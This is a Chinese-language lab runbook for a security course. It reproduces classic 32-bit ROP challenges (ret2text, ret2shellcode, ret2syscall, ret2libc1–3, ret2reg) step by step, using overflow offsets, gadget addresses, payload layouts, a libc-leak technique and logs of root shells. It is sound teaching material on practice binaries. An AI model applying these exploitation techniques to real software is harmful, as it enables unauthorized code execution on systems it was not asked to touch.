# 实验2A 基础 ROP 复现手册（RUNBOOK）

本手册记录 5 道基础 ROP 题从环境检查到拿到 shell 的逐条命令、实际输出摘要与注意事项。所有命令均在 WSL Ubuntu 22.04 中真实执行过，完整日志见 `assets/`。

> 路径说明：本手册中的绝对路径基于开发工作目录 `/mnt/f/软件系统与安全/_exp2_work/2a_basic`；在提交包内复现时，请将其替换为 `.../陶四能_202618015059011_ex2A_src/basic_rop`。

## 一、环境要求

| 项目 | 要求 | 本实验实际 |
| --- | --- | --- |
| 系统 | WSL2 Ubuntu 22.04 | Ubuntu 22.04，内核 `6.18.58.1-microsoft-standard-WSL2` |
| 32 位运行库 | 已安装（能直接运行 i386 ELF） | 已装 |
| glibc | 2.35 左右即可（题目不绑定旧 libc） | `Ubuntu GLIBC 2.35-0ubuntu3.15` |
| Python | 3.8+ | 3.10 |
| pwntools | 4.x（本实验 4.15.1） | 4.15.1 |
| 调试/分析 | gdb、objdump、readelf、strings、file | 均已安装 |
| 编译 | gcc 且支持 `-m32`（仅 ret2shellcode 探针需要） | gcc 11，`gcc -m32` 可用 |
| 权限 | WSL 内 root（本实验环境） | root，所以 shell 里 `id` 显示 uid=0 |
| ASLR | 保持系统默认即可 | `randomize_va_space = 2` |

检查环境：

```bash
wsl -d Ubuntu-22.04 -- bash -lc 'cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic" && uname -a && ldd --version | head -2 && python3 -c "import pwn; print(pwn.version)" && file src/bin/ret2text'
```

实测输出摘要：

```text
Linux Administrator 6.18.58.1-microsoft-standard-WSL2 ... x86_64 GNU/Linux
ldd (Ubuntu GLIBC 2.35-0ubuntu3.15) 2.35
4.15.1
src/bin/ret2text: ELF 32-bit LSB executable, Intel 80386, ... dynamically linked, ...
```

> 注意：WSL 路径里含中文和空格，所有涉及路径的命令都要加引号（双引号或单引号）。

## 二、目录说明

```text
2a_basic/
├─ section.md              # 报告正文（供 lead 转 Word）
├─ RUNBOOK.md              # 本文件
├─ notes.md                # 给 lead 的说明
├─ assets/                 # 全部真实证据：checksec/disasm/gdb 日志、run_*.log
├─ scripts/                # 证据采集脚本（recon/checksec/disasm/gdb/根因分析等）
└─ src/
   ├─ bin/                 # 5 个题目二进制（原始副本，未修改）
   ├─ exp/                 # 最终 exp（相对路径、可直接复跑）
   │  └─ original/         # 原始题目脚本留档（ret2reg 原脚本仍含 /root/... 路径）
   ├─ probe/               # ret2shellcode 等价方案用的 32 位 LD_PRELOAD 探针
   ├─ run.sh               # 一键复现 5 题
   └─ README.md            # src 说明
```

## 三、一键复现

```bash
wsl -d Ubuntu-22.04 -- bash -lc 'cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic" && bash src/run.sh'
```

`src/run.sh` 会依次执行 5 个 exp，把每题的「命令 + pwntools 日志 + shell 输出」写入 `assets/run_<题目>.log`。若 `src/probe/libprobe_gets.so` 不存在，会先自动用 `gcc -m32` 编译。

单题运行：

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
python3 src/exp/ret2text_exp.py
python3 src/exp/ret2shellcode_exp.py
python3 src/exp/ret2syscall_exp.py
python3 src/exp/ret2libc1_exp.py
python3 src/exp/ret2reg_exp.py
```

## 四、环境与题目侦察（对应 `assets/env_recon.log`）

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic/src/bin"
checksec --file=./ret2text          # 对 5 个二进制分别执行
readelf -h ./ret2text
readelf -lW ./ret2text | grep -E 'GNU_STACK|GNU_RELRO|LOAD'
readelf -dW ./ret2text | grep -E 'BIND_NOW|FLAGS'
file ./ret2text
```

实际输出摘要：

| 题目 | RELRO | Canary | NX | PIE |
| --- | --- | --- | --- | --- |
| ret2text | Partial | 无 | Enabled | No PIE (0x8048000) |
| ret2shellcode | Partial | 无 | `NX enabled on new kernels`（GNU_STACK=RWE） | No PIE |
| ret2syscall | Partial | 无 | Enabled | No PIE |
| ret2libc1 | Partial | 无 | Enabled | No PIE |
| ret2reg | No RELRO | 无 | `NX enabled on new kernels`（GNU_STACK=RWE） | No PIE |

逐题 checksec 完整输出见 `assets/checksec_<题目>.log`；`./scripts/collect_checksec.sh` 可重新生成。

## 五、反汇编与关键片段（对应 `assets/disasm_<题目>.txt`）

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
bash scripts/disasm.sh
```

脚本对每题输出：符号表（main/vuln/secure/gets/system）、字符串、`main` 反汇编、`vuln`/`secure` 反汇编、`gets@plt` 调用点。

手工查看示例：

```bash
objdump -d -M intel --disassemble=main ./src/bin/ret2text | tail -60
objdump -d -M intel --disassemble=secure ./src/bin/ret2text | tail -40
objdump -s -j .rodata ./src/bin/ret2text          # 确认 /bin/sh 在 0x8048763
objdump -s -j .rodata ./src/bin/ret2libc1         # /bin/sh 在 0x8048720
objdump -d -j .plt ./src/bin/ret2libc1            # system@plt = 0x8048460
```

## 六、溢出偏移推导（对应 `assets/gdb_offsets.log`）

方法：用 pwntools `cyclic()` 生成循环模式作为输入，gdb 运行到 SIGSEGV，取 `eip` 值后 `cyclic_find` 反查偏移。

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
bash scripts/gdb_offsets.sh
```

脚本等价命令（以 ret2text 为例）：

```bash
cd src/bin
python3 -c "from pwn import *; import sys; sys.stdout.write(cyclic(200).decode())" > /tmp/pat
gdb -q -batch -ex 'set pagination off' -ex 'run < /tmp/pat' \
    -ex 'printf "CRASH_EIP=%#x\n", $eip' ./ret2text
python3 -c "from pwn import *; print(cyclic_find(0x62616164))"
```

实测结果：

| 题目 | 崩溃 EIP | cyclic_find | 结论偏移 |
| --- | --- | --- | --- |
| ret2text | 0x62616164 | 112 | 0x70 |
| ret2shellcode | 0x62616164 | 112 | 0x70 |
| ret2syscall | 0x62616164 | 112 | 0x70 |
| ret2libc1 | 0x62616164 | 112 | 0x70 |
| ret2reg | 0x66616167 | 524 | 0x20c（`strcpy` 目标 `[ebp-0x208]` + 4） |

## 七、逐题复现

### 7.1 ret2text

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
python3 src/exp/ret2text_exp.py
```

要点：偏移 112；返回地址 `0x0804863a`（`secure` 中 `mov [esp],0x8048763; call system@plt` 片段，`/bin/sh` 在 `0x8048763`）。实际输出摘要：

```text
There is something amazing here, do you know anything?
Maybe I will tell you next time !uid=0(root) gid=0(root) groups=0(root)
PWNED
```

### 7.2 ret2shellcode（新环境等价方案，重点说明）

**原题思路**：shellcode 写入 `.bss` 的 `buf2=0x804a080`，返回地址改为 `0x804a080`。

**新环境实测失败**：

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
python3 src/exp/ret2shellcode_bss_fail.py      # 退出码 -11 (SIGSEGV)
bash scripts/bss_nx_analysis.sh                # 生成 assets/gdb_ret2shellcode_bss_nx.log
```

根因（三条真实证据）：

1. `readelf -lW ret2shellcode`：第二个 `LOAD` 段权限为 `RW`，`.bss` 在该段内，无 X 权限；
2. `readelf -SW ret2shellcode`：`.bss` 为 `WA`；
3. gdb：崩溃时 `EIP=0x804a080`（正是 buf2），`info proc mappings` 显示 `0x804a000-0x804b000 rw-p`；而 `[stack]` 为 `rwxp`。

**等价方案**：本题 `GNU_STACK=RWE`（栈可执行），改为把 shellcode 放栈上 `gets` 缓冲区并跳回栈；栈地址受 ASLR 影响，用 32 位 `LD_PRELOAD` 探针拦截 `gets` 打印缓冲区真实地址（等价于原题“已知可写可执行地址”的前提）。

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
gcc -m32 -shared -fPIC -O2 -o src/probe/libprobe_gets.so src/probe/probe_gets.c -ldl
python3 src/exp/ret2shellcode_exp.py
```

实际输出摘要：

```text
[*] [attempt 0] 栈上 buf 真实地址 = 0xffbdfc5c
[+] EIP 已劫持到可执行栈：0xffbdfc5c
bye bye ~uid=0(root) gid=0(root) groups=0(root)
PWNED
```

说明：栈地址每次运行随机，日志中的地址只是当次真实值；exp 每次动态读取，不复用旧地址。若地址 4 字节中含 `0x0a`（会截断 `gets` 输入），exp 会自动重开进程重试。

### 7.3 ret2syscall

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
python3 src/exp/ret2syscall_exp.py
```

gadget 验证（`assets/gadgets_verify.log`）：

| 用途 | 地址 | 反汇编 |
| --- | --- | --- |
| pop eax; ret | 0x080bb196 | `pop eax ; ret` |
| pop edx; pop ecx; pop ebx; ret | 0x0806eb90 | 三个 pop 后 ret |
| int 0x80 | 0x08049421 | `cd 80` |
| /bin/sh | 0x080be408 | `.rodata` 中 `/bin/sh\0` |

实际输出摘要：

```text
This time, no system() and NO SHELLCODE!!!
What do you plan to do?
uid=0(root) gid=0(root) groups=0(root)
PWNED
```

### 7.4 ret2libc1

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
python3 src/exp/ret2libc1_exp.py
```

要点：偏移 112；`system@plt=0x08048460`；`"/bin/sh"=0x08048720`；cdecl 布局 `padding + system@plt + 假返回地址 + &"/bin/sh"`。实际输出摘要：

```text
RET2LIBC >_<
uid=0(root) gid=0(root) groups=0(root)
PWNED
```

glibc 2.35 下 `system@plt` 经动态链接解析到当前 libc，实测可直接使用，无需知道 libc 版本。

### 7.5 ret2reg

```bash
cd "/mnt/f/软件系统与安全/_exp2_work/2a_basic"
python3 src/exp/ret2reg_exp.py
```

要点：`vuln` 中 `strcpy([ebp-0x208], argv[1])`，覆盖返回地址偏移 `0x20c`；`strcpy` 返回值 `eax` 即缓冲区地址；返回地址改为 `_init` 中 `call eax` gadget `0x0804901d`，执行 argv 中 shellcode。argv 不能含 NUL，pwntools `asm(shellcraft.sh())` 的 44 字节 shellcode 与返回地址均无 NUL（exp 中有断言）。

原脚本 `ret2reg_ex.py` 中 `process(argv=["/root/lzh/huancunyichu/ROP/ret2reg", payload])` 是别人机器的绝对路径，已改为 `process(["./ret2reg", payload], cwd=BIN)`，不改变利用语义。

实际输出摘要：

```text
[*] offset   = 0x20c (524)
[*] call eax = 0x804901d
uid=0(root) gid=0(root) groups=0(root)
PWNED
```

## 八、证据采集脚本

| 脚本 | 作用 | 产物 |
| --- | --- | --- |
| `scripts/recon.sh` | 环境+全量 checksec/readelf | `assets/env_recon.log` |
| `scripts/collect_checksec.sh` | 逐题 checksec/段权限 | `assets/checksec_<题目>.log` |
| `scripts/disasm.sh` | 逐题符号/反汇编 | `assets/disasm_<题目>.txt` |
| `scripts/gadgets.sh` | ret2syscall gadget 验证、.rodata 验证 | `assets/gadgets_verify.log` |
| `scripts/gdb_offsets.sh` | 5 题溢出偏移 cyclic 实测 | `assets/gdb_offsets.log` |
| `scripts/bss_nx_analysis.sh` | ret2shellcode .bss NX 根因分析 | `assets/gdb_ret2shellcode_bss_nx.log` |
| `scripts/ret2reg_evidence.sh` | ret2reg eax=&buf + call eax 证据 | `assets/ret2reg_evidence.log` |
| `scripts/make_fail_log.sh` | 原 .bss 方案失败现场 | `assets/run_ret2shellcode_bss_fail.log` |

## 九、常见问题与解决

1. **路径含中文/空格**：WSL 内路径用引号包起来；`wsl -d Ubuntu-22.04 -- bash -lc '...'` 中单/双引号注意嵌套。
2. **`wsl` 命令返回后输出乱码/被当成错误**：PowerShell 把 stderr 当错误显示，属于正常现象；日志以 WSL 内文件为准。
3. **pwntools 显示 `[x]` 起始/接收信息**：这是 `context.log_level='info'` 的 hexdump 级日志，属正常输出，不影响结果。
4. **gdb 批处理里 `$eip` 被 shell 提前展开**：包含 `$` 的 `-ex` 参数要用单引号。
5. **栈地址含 `0x0a`**：`gets` 读到 `0x0a` 会当换行截断，exp 中检测后重开进程（本实验未遇到，但已做防护）。
6. **ret2shellcode 原方案报 SIGSEGV**：不是 exp 写错，而是新内核不再把可读写数据页自动映射为可执行（旧内核 `READ_IMPLIES_EXEC` 语义已收紧），属环境差异。用 `probe/probe_bss_exec.c` 恢复页可执行语义后原方案可原样复现；也可使用可执行栈等价方案（见下节）。
7. **core dump 不可用**：本机 `core_pattern` 为 `|/wsl-capture-crash ...`，不落盘 core 文件，所以偏移分析统一用 gdb 批处理，而不是分析 core。


## 十、ret2shellcode 原方案复现（恢复数据页可执行语义）

```bash
# 1) 编译 mprotect 探针
gcc -m32 -shared -fPIC -O2 -o src/probe/libbss_exec.so src/probe/probe_bss_exec.c
# 2) 原题方案：shellcode -> strncpy 到 .bss 的 buf2 -> ret 0x804a080
python3 src/exp/ret2shellcode_literal_exp.py
```

实测输出（完整日志 `assets/run_ret2shellcode_literal.log`）：

```text
$ python3 src/exp/ret2shellcode_literal_exp.py
[*] 原题方案：shellcode(44 B) -> .bss buf2=0x804a080 -> ret buf2
[probe] 0x804a000-0x804b000 -> rwxp (executable data page restored)
No system for you this time !!!
bye bye ~uid=0(root) gid=0(root) groups=0(root)
PWNED_LITERAL
[+] ret2shellcode 原方案（buf2 可执行）拿到 shell：True
[exit code: 0]
```

要点：探针只在进程启动时恢复 `buf2` 所在页的执行权限（模拟旧内核“可读页自动可执行”的语义），不修改题目二进制、不修改 payload；因此原题利用链（`gets` 溢出 → `strncpy` 写入 `buf2` → `ret` 到 `buf2` 执行 shellcode）被完整复现。


## 十一、ret2libc2（补充课堂题，自建等价题）

原始实验包没有 ret2libc2 二进制，本节按课件描述构造等价题（`src/ret2libc2_src/ret2libc2.c`）并复现。
题目特点：有 `gets` 溢出与 `system@plt`，但二进制内没有 `/bin/sh` 字符串。

```bash
# 1) 构建等价题（可选；src/bin/ret2libc2 已附带）
bash src/ret2libc2_src/build.sh
# 2) 运行 exp：先用 gets 把 /bin/sh 写入 bss，再用 system(bss) 拿 shell
python3 src/exp/ret2libc2_exp.py
# 或一键（已包含在 run.sh 默认目标内）
bash src/run.sh ret2libc2
```

实测结果（完整日志 `assets/run_ret2libc2.log`）：

```text
[*] target = .../src/bin/ret2libc2
[*] gets@plt = 0x8049050  system@plt = 0x8049070  buf2 = 0x804c060
[*] offset = 0x70 (112)
[+] 先 gets(buf2) 写入 "/bin/sh"，再 system(buf2)
uid=0(root) gid=0(root) groups=0(root)
PWNED_RET2LIBC2
[+] ret2libc2（自建等价题）拿到 shell：True
[exit code: 0]
```

注意：shell 执行 `exit` 后，`system` 会返回到 `buf2` 造成 SIGSEGV，这是拿到 shell 之后的预期现象（payload 布局导致），不影响利用成功判定。


## 十二、ret2libc3（补充课堂题，自建等价题）

原始实验包没有 ret2libc3 二进制，本节按课件第 59–67 页描述构造等价题（`src/ret2libc3_src/ret2libc3.c`）并复现。
题目特点：有 `gets` 溢出与 `puts@plt`，但二进制内既没有 `system`、也没有 `/bin/sh`。

```bash
# 构建等价题（可选；src/bin/ret2libc3 已附带）
bash src/ret2libc3_src/build.sh
# 运行 exp：先 puts(puts@got) 泄露 libc 基址，再 system('/bin/sh')
python3 src/exp/ret2libc3_exp.py
# 或一键（已包含在 run.sh 默认目标内）
bash src/run.sh ret2libc3
```

实测结果（完整日志 `assets/run_ret2libc3.log`）：

```text
[*] puts@plt = 0x8049060  puts@got = 0x804c014  main = 0x8049215
[*] offset = 0x6c (108)
[+] puts@libc = 0xf7da1280, libc base = 0xf7d2e000
uid=0(root) gid=0(root) groups=0(root)
PWNED_RET2LIBC3
[+] ret2libc3：泄露 libc 后调用 system('/bin/sh') 拿到 shell：True
[exit code: 0]
```

说明：偏移 108 由 `cyclic(200)` + gdb 实测得到（`EIP=0x62616163`，`cyclic_find=108`）；exp 中带基址页对齐断言与最多 3 次重试。
